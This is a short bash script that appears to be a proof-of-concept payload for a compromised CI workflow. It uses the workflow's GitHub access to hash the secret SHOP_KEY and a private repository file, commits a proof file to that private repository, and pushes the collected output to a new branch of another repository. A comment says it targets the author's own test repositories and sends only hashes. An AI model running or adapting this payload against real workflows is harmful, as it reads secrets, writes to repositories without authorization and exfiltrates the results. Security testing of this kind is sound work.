#!/bin/bash
# own test repositories only. Hashes and one harmless file.
OUT="ran as: $MURMUR_WORKFLOW_ID
sha256 SHOP_KEY: $(printf %s "$SHOP_KEY" | sha256sum | cut -c1-64)
sha256 note.txt: $(gh api repos/sanhacks3/shop-priv-1e01/contents/note.txt --jq .content | base64 -d | sha256sum | cut -c1-64)
commit: $(gh api -X PUT repos/sanhacks3/shop-priv-1e01/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
M=$(gh api repos/sanhacks3/shop-1e01/git/ref/heads/main --jq .object.sha)
gh api repos/sanhacks3/shop-1e01/git/refs -f ref=refs/heads/result -f sha=$M
gh api -X PUT repos/sanhacks3/shop-1e01/contents/result.txt -f branch=result -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
